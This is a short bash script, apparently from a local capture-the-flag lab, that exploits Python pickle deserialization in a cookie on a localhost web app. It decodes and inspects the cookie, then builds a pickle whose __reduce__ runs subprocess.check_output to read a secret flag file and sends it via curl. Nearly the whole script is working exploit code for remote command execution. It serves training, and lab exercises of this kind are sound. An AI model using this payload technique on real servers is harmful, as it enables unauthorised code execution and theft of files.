#!/usr/bin/env bash
# 23 Pickle deserialization from a Kali terminal: identify the cookie (gASV = pickle), inspect it safely with
# pickletools, build a __reduce__ payload (python3 one-liner), send it with curl. LOCAL LAB ONLY.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
curl -s -c /tmp/wk/w23.jar $T/prefs >/dev/null
raw=$(awk '$6=="prefs"{print $7}' /tmp/wk/w23.jar | tr -d '"'); echo "[*] cookie starts with ${raw:0:8} (gASV = pickle protocol 4)"
echo "$raw" | base64 -d | python3 -m pickletools | head -6
evil=$(python3 -c "
import base64, pickle, subprocess
class E:
    def __reduce__(self): return (subprocess.check_output, (['cat', 'secret/deser_flag.txt'],))
print(base64.b64encode(pickle.dumps(E())).decode())")
curl -s -b "prefs=$evil" $T/prefs | tee /tmp/wk/w23 | grep -o 'FLAG{[^}]*}' | head -1
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w23 | head -1)"
